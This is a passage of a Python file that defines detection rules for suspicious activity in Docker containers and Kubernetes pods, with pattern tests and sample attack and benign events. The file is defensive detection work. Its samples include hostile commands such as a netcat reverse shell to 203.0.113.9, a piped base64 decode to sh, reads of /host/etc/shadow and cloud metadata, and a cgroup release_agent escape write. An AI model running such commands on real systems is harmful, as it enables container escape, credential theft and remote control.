        _started(image="evil/miner"), ("docker", "container_start", {"image": "nginx:latest"}, None),
        {"allowed_images": ["nginx:latest"]}, on=False)
_docker("root_container", "Container running as root", "info", ["T1610"], ["Container Run as Root User"],
        "Off by default: most images run as root.",
        [_STARTED, _container("not root", lambda b, p: b.get("user", "").split(":")[0] in ("", "0", "root")
                              and "runs as root", "a root container")],
        _started(user=""), _started(user="1000"), on=False)
_docker("container_device", "Host device given to a container", "high", ["T1611"],
        ["Privileged Container Device Access"], "A disk or memory device of the host is open to a container.",
        [_STARTED, _container("no disk or memory device", lambda b, p: ", ".join(
            d for d in b.get("devices", []) if re.match(r"/dev/(?:sd|nvme|vd|xvd|mem|kmem)", d)), "a host device")],
        _started(devices=["/dev/sda"]), _started(devices=["/dev/ttyUSB0"]))
_docker("gpu_container", "Container given a GPU", "info", ["T1610"], ["Container Accessing GPU Device"],
        "Off by default: for hosts where GPU use should be rare.",
        [_STARTED, _container("no GPU", lambda b, p: b.get("gpu") and "a GPU", "GPU access")],
        _started(gpu=True), _started(), on=False)


# ---- Docker: what runs inside ----
def _inside(rule_id, name, severity, technique_ids, upstream, description, conditions, attack, benign, params=None,
            on=True):
    _docker(rule_id, name, severity, technique_ids, upstream, description, [_IN_PROCESS, *conditions], attack, benign,
            params, on)


_LS = _exec("ls", "/app")
_inside("container_shell", "Shell opened in a container", "medium", ["T1609"], ["Terminal shell in container"],
        "Someone or something started a shell inside a running container.", [_program("a shell")],
        _exec("sh"), _LS, {"programs": list(_SHELLS)})
_inside("container_package_manager", "Package manager run in a container", "high", ["T1105"],
        ["Launch Package Management Process in Container"],
        "Installing software in a running container is unusual: images are rebuilt instead.",
        [_program("a package manager")], _exec("apt-get", "install", "nmap"), _LS,
        {"programs": ["apt", "apt-get", "dpkg", "yum", "dnf", "rpm", "apk", "microdnf", "pip", "gem"]})
_inside("container_network_tool", "Network tool run in a container", "high", ["T1046"],
        ["Launch Suspicious Network Tool in Container"], "A scanner, capture or netcat tool ran in a container.",
        [_program("a network tool")], _exec("nmap", "-sS", "172.17.0.0/16"), _LS,
        {"programs": ["nc", "ncat", "netcat", "nmap", "tcpdump", "tshark", "masscan", "socat", "zmap", "dig",
                      "nslookup"]})
_inside("container_remote_copy", "Remote copy tool run in a container", "medium", ["T1105"],
        ["Launch Remote File Copy Tools in Container"], "A tool that copies files to or from another machine.",
        [_program("a remote copy tool")], _exec("scp", "a", "host:b"), _LS, {"programs": ["scp", "rsync", "sftp"]})
_inside("container_download", "File downloaded inside a container", "high", ["T1105"],
        ["Launch Ingress Remote File Copy Tools in Container"], "curl saving to a file, or wget, in a container.",
        [_command(r"(?:^|/)wget |(?:^|/)curl(?=\s).*(?:\s-[a-z]*[oO]\b|--output|--remote-name)", "a download to a file")],
        _exec("curl", "-o", "/tmp/x", "http://203.0.113.9/x"), _exec("curl", "http://localhost/health"))
_inside("container_k8s_client", "Cluster client run in a container", "high", ["T1609"],
        ["Kubernetes Client Tool Launched in Container"], "A container manager client ran inside a container.",
        [_program("a cluster client")], _exec("kubectl", "get", "pods"), _LS,
        {"programs": ["kubectl", "oc", "helm", "crictl", "ctr", "docker", "nerdctl"]})
_inside("container_decode_payload", "Payload decoded in a container", "medium", ["T1140"],
        ["Decoding Payload in Container"], "base64 decoding in a container, used to smuggle scripts.",
        [_command(r"base64 (?:.*\s)?(?:-d|--decode)\b", "base64 decoding")],
        _exec("sh", "-c", "echo aWQ= | base64 -d | sh"), _exec("base64", "file"))
_inside("container_netcat_shell", "Netcat shell in a container", "critical", ["T1059.004"],
        ["Netcat Remote Code Execution in Container"], "netcat told to run a program for whoever connects.",
        [_command(r"(?:^|/)(?:nc|ncat|netcat)(?:\.\w+)?(?=\s).*(?:\s-[a-z]*[ec]\b|--exec|--sh-exec)", "netcat running a program")],
        _exec("nc", "-e", "/bin/sh", "203.0.113.9", "4444"), _exec("curl", "-s", "telnet://db:5432"))
_inside("container_npm_network", "Network tool during a package install", "high", ["T1195"],
        ["Network Tool Executed During NPM Package Install"],
        "npm install started a network tool, as a poisoned package would.",
        [_program("a network tool"), _when("not started by npm", lambda e, p: (
            "parent", e.get("parent_cmdline"), "started by npm")
            if re.search(r"\bnpm(?:-cli\.js)?\b.* (?:install|ci)\b", e.get("parent_cmdline") or "") else None)],
        _exec("curl", "http://203.0.113.9", parent_cmdline="npm install"),
        _exec("curl", "http://203.0.113.9", parent_cmdline="sh start.sh"),
        {"programs": ["curl", "wget", "nc", "ncat", "netcat", "socat"]})
_inside("container_gpu_tool", "GPU tool run in a container", "info", ["T1082"], ["GPU Management Tool Run in Container"],
        "Off by default.", [_program("a GPU tool")], _exec("nvidia-smi"), _LS,
        {"programs": ["nvidia-smi", "nvidia-settings", "rocm-smi"]}, on=False)
_inside("container_mount", "mount run in a privileged container", "critical", ["T1611"],
        ["Mount Launched in Privileged Container"], "The usual first step of reaching the host's disk.",
        [_PRIVILEGED, _program("mount")], _exec("mount", "/dev/sda1", "/mnt", box={"privileged": True}),
        _exec("mount"), {"programs": ["mount"]})
_inside("container_debugfs", "debugfs run in a privileged container", "critical", ["T1611"],
        ["Debugfs Launched in Privileged Container"], "debugfs reads the host's disk directly.",
        [_PRIVILEGED, _program("debugfs")], _exec("debugfs", "/dev/sda1", box={"privileged": True}),
        _exec("debugfs", "/dev/sda1"), {"programs": ["debugfs"]})
_inside("container_read_environ", "Another process's environment read in a container", "high", ["T1552.001"],
        ["Read environment variable from /proc files"], "Environment variables often hold passwords and keys.",
        [_command(r"/proc/[^ ]*/environ", "a read of an environment file")], _exec("cat", "/proc/1/environ"), _LS)
_inside("container_cloud_metadata", "Cloud metadata service contacted from a container", "high", ["T1552.005"],
        ["Contact EC2 Instance Metadata Service From Container", "Contact cloud metadata service from container"],
        "The metadata address hands out cloud credentials. Seen on the command line only.",
        [_command(r"169\.254\.169\.254", "the metadata address")],
        _exec("curl", "http://169.254.169.254/latest/meta-data/"), _exec("curl", "http://api/health"))
_inside("container_new_executable", "File made executable in a container", "medium", ["T1059"],
        ["Container Drift Detected (chmod)"], "A container changing what can run has drifted from its image.",
        [_command(r"(?:^|/)chmod (?:.*\s)?(?:[ugoa]*\+[rw]*x|[0-7]?[1357][0-7]{2}\b)", "a file made executable")],
        _exec("chmod", "+x", "/tmp/x"), _exec("chmod", "644", "/tmp/x"))
_inside("container_dropped_binary", "Program run that is not in the image", "critical", ["T1105"],
        ["Drop and execute new binary in container"], "The program was added after the container started.",
        [_when("the program came with the image", lambda e, p: ("exe", e.get("exe"), "added after the start")
               if e.get("upper_layer") else None)],
        _exec("/tmp/x", upper_layer=True), _LS)
_inside("container_release_agent", "Container escape through release_agent", "critical", ["T1611"],
        ["Detect release_agent File Container Escapes"], "Writing release_agent runs a command on the host.",
        [_command(r"release_agent", "the release_agent file")],
        _exec("sh", "-c", "echo /x > /sys/fs/cgroup/rdma/release_agent"), _LS)
_inside("container_namespace", "Namespace tool run in a container", "high", ["T1611"],
        ["Change namespace privileges via unshare"], "unshare or nsenter inside a container is an escape step.",
        [_program("a namespace tool")], _exec("unshare", "-Urm"), _LS, {"programs": ["unshare", "nsenter"]})
_inside("container_host_path", "Host filesystem reached from a container", "high", ["T1611"],
        ["Container Access to Host Sensitive Paths"], "A command uses a folder where the host is usually mounted.",
        [_command(r"(?:^|\s|\")/(?:host|rootfs|hostfs)/", "a host folder")], _exec("cat", "/host/etc/shadow"), _LS)
_inside("container_entrypoint", "Container runtime binary reached from a container", "critical", ["T1611"],
        ["Modify Container Entrypoint"], "Writing through /proc/self/exe is how runc escapes work.",
        [_command(r"/proc/(?:self|1)/(?:exe|fd/)", "the runtime's own files")],
        _exec("sh", "-c", "cp x /proc/self/exe"), _LS)

# ---- The Verbose Agent's sensor: environment variables ----
_ENV_OPERATIONS = ("Process Environment", "Container Process")
_PROXY = ("HTTP_PROXY", "HTTPS_PROXY", "http_proxy", "https_proxy")


def _variable(names, meaning):
    def test(e, p):
        env = e.get("env") or {}
        found = next((n for n in names if env.get(n)), None)
        if found:
            return "env", f"{found}={env[found]}", meaning
    return _when(f"none of {', '.join(names)} is set", test)


def _env_start(*argv, env, **process):
    """A program start as the sensor records it on the host (no container)."""
    return ("docker", "sensor_exec", None, {"exe": argv[0], "cmdline": " ".join(argv), "env": env, **process})


_add("proxy_environment", "Download or login tool given a proxy", "medium", ["T1090"],
     ["Program run with disallowed http proxy env"],
     "A tool that reaches other machines was started with a proxy variable, which sends its traffic elsewhere. "
     "Off by default: put the proxies your servers really use in `ignore_commands`, or leave it off.",
     [_op(*_ENV_OPERATIONS), _program("a network tool"), _variable(_PROXY, "a proxy for its traffic")],
     [_env_start("/usr/bin/curl", "https://example.com/", env={"http_proxy": "http://203.0.113.9:3128"})],
     [_env_start("/usr/bin/curl", "https://example.com/", env={})],
     {"programs": ["curl", "wget", "ssh", "scp", "sftp", "git"]}, needs="environment",
     operations=_ENV_OPERATIONS, on=False)
_add("env_privilege_escalation", "Privilege program started with GLIBC_TUNABLES", "critical", ["T1068"],
     ["Potential Local Privilege Escalation via Environment Variables Misuse"],
     "A program that runs as root was started with GLIBC_TUNABLES set, the way the Looney Tunables flaw is used.",
     [_op(*_ENV_OPERATIONS), _program("a program that runs as root"),
      _variable(("GLIBC_TUNABLES",), "a loader setting handed to a privileged program"), _NOT_ROOT],
     [_env_start("/usr/bin/su", "--help", env={"GLIBC_TUNABLES": "glibc.tune.tunables=x"}, user="uid:1000")],
     [_env_start("/usr/bin/su", "--help", env={}, user="uid:1000")],
     {"programs": ["su", "sudo", "pkexec", "passwd", "mount", "umount", "newgrp", "chsh", "chfn", "gpasswd"]},
     needs="environment", operations=_ENV_OPERATIONS)


# ---- The Verbose Agent's sensor: inside containers ----
def _sensor(rule_id, name, severity, technique_ids, upstream, description, operation, conditions, attack, benign,
            params=None, on=True):
    _add(rule_id, name, severity, technique_ids, upstream, description, [_op(operation), *conditions], [attack],
         [benign], params, needs="sensor", operations=(operation,), on=on, collection="docker")


def _seen(kind, box=None, **process):
    return ("docker", kind, box or {}, {"exe": "/usr/bin/python3", **process})


def _connects(address, port, **process):
    return _seen("sensor_connect", dest_ip=address, dest_port=port, **process)


_POD = _when("not a Kubernetes pod", lambda e, p: ("namespace", e.get("namespace") or "?", "a Kubernetes pod")
             if e.get("k8s") else None)
_sensor("container_drift_create", "Executable file created in a container", "medium", ["T1105"],
        ["Container Drift Detected (open+create)"], "A new file that can be run appeared after the container started.",
        "Container File Created",
        [_when("a temporary package file", lambda e, p: ("file_path", e["file_path"], "a new executable file")
               if e.get("file_path") and not e["file_path"].startswith(("/var/lib/dpkg/", "/var/lib/rpm/")) else None)],
        _seen("sensor_file", file_path="/tmp/x", mode=0o755),
        _seen("sensor_file", file_path="/var/lib/dpkg/tmp.ci/postinst", mode=0o755))
_sensor("container_packet_socket", "Packet socket created in a container", "high", ["T1040"],
        ["Packet socket created in container"], "A raw packet socket can read and forge the network's traffic.",
        "Packet Socket Created", [], _seen("sensor_packet"), _connects("10.0.0.5", 443))
_sensor("container_stream_redirect", "Shell streams sent to the network in a container", "critical", ["T1059.004"],
        ["Redirect STDOUT/STDIN to Network Connection in Container"],
        "Input or output was pointed at a network connection, which is how a reverse shell works.",
        "Container Stream Redirected", [_ADDRESS],
        _seen("sensor_redirect", exe="/usr/bin/bash", dest_ip="203.0.113.9", dest_port=4444, fd=0),
        _seen("sensor_redirect", exe="/usr/bin/bash", dest_ip="127.0.0.1", dest_port=4444, fd=0))


# ---- The Verbose Agent's sensor: Kubernetes ----
_sensor("k8s_api_contact", "Kubernetes API contacted from a pod", "medium", ["T1613"],
        ["Contact K8S API Server From Container"],
        "A program in a pod connected to the cluster's API. Put the programs that should in `ignore_programs`, and "
        "your API address in `api_servers`.", "Container Connect",
        [_POD, _when("not the API server", lambda e, p: ("dest_ip", e["dest_ip"], "the cluster's API")
                     if e.get("dest_port") == 6443 or rt._in_networks(e.get("dest_ip"), p["api_servers"]) else None)],
        _connects("10.96.0.1", 443, k8s=True, namespace="default"), _connects("10.96.0.1", 443),
        {"api_servers": ["10.96.0.1", "10.43.0.1"]})
_sensor("k8s_nodeport", "NodePort connection from a pod", "medium", ["T1046"],
        ["Unexpected K8s NodePort Connection"],
        "A pod connected to a port in the NodePort range. Off by default: other services use these ports too.",
        "Container Connect",
        [_POD, _when("not a NodePort", lambda e, p: ("dest_port", e["dest_port"], "the NodePort range")
                     if 30000 <= (e.get("dest_port") or 0) <= 32767 else None)],
        _connects("10.0.0.7", 30080, k8s=True), _connects("10.0.0.7", 443, k8s=True), on=False)
_sensor("k8s_outside_subnet", "Pod connected outside your subnets", "medium", ["T1041"],
        ["Network Connection outside Local Subnet"],
        "A pod connected to an address outside `allowed_subnets`. Off by default: set your subnets first.",
        "Container Connect",
        [_POD, _ADDRESS, _when("inside `allowed_subnets`", lambda e, p: (
            "dest_ip", e["dest_ip"], "outside your subnets")
            if not rt._in_networks(e.get("dest_ip"), p["allowed_subnets"]) else None)],
        _connects("45.9.20.1", 443, k8s=True), _connects("10.0.0.7", 443, k8s=True),
        {"allowed_subnets": ["10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16", "127.0.0.0/8", "fd00::/8"]}, on=False)
_inside("k8s_exfil_archive", "Files archived out of a pod", "high", ["T1041"],
        ["Exfiltrating Artifacts via Kubernetes Control Plane"],
        "tar writing to its output in a pod is what kubectl cp runs to copy files out through the control plane.",
        [_POD, _program("an archiver"),
         _command(r"\btar (?:-?[a-z]*c[a-z]*f -|.*--create.*--file[= ]-)(?:\s|$)", "an archive written to the output")],
        _seen("sensor_exec", exe="tar", cmdline="tar cf - /var/run/secrets", k8s=True),
        _seen("sensor_exec", exe="tar", cmdline="tar xf -", k8s=True),
        {"programs": ["tar"]})
RULES[-1]["needs"] = "sensor"   # only the sensor knows that a process is in a pod

# --- The catalogue of upstream rules ----------------------------------------------------------

# Upstream rules that cannot run here: name -> (collection, file, why).
UNSUPPORTED = {
    "Unexpected UDP Traffic": ("host", INCUBATING, "auditd does not say whether a connection is UDP"),
    "Java Process Class File Download": ("host", SANDBOX, "needs the content of network traffic"),
}
# Upstream rules the first runtime_* rules (runtime_rules.py) already stand for.
COVERED = {
    "service_shell": ["Run shell untrusted"],
    "service_tool": ["Web Server Spawned Suspicious Child Process"],
    "service_sudo": ["System user interactive"],
    "temp_execution": ["Execution from /dev/shm"],
    "reverse_shell": ["Netcat/Socat Remote Code Execution on Host", "Reverse Shell from Web Server"],
    "log_tampering": ["Clear Log Activities", "Delete or rename shell history"],
    "ssh_authorized_keys": ["Adding ssh keys to authorized_keys"],
    "cron_change": ["Schedule Cron Jobs"],
    "systemd_persistence": ["Write below etc"],
    "identity_file_write": ["User mgmt binaries"],
    "kernel_module_load": ["Linux Kernel Module Injection Detected"],
}
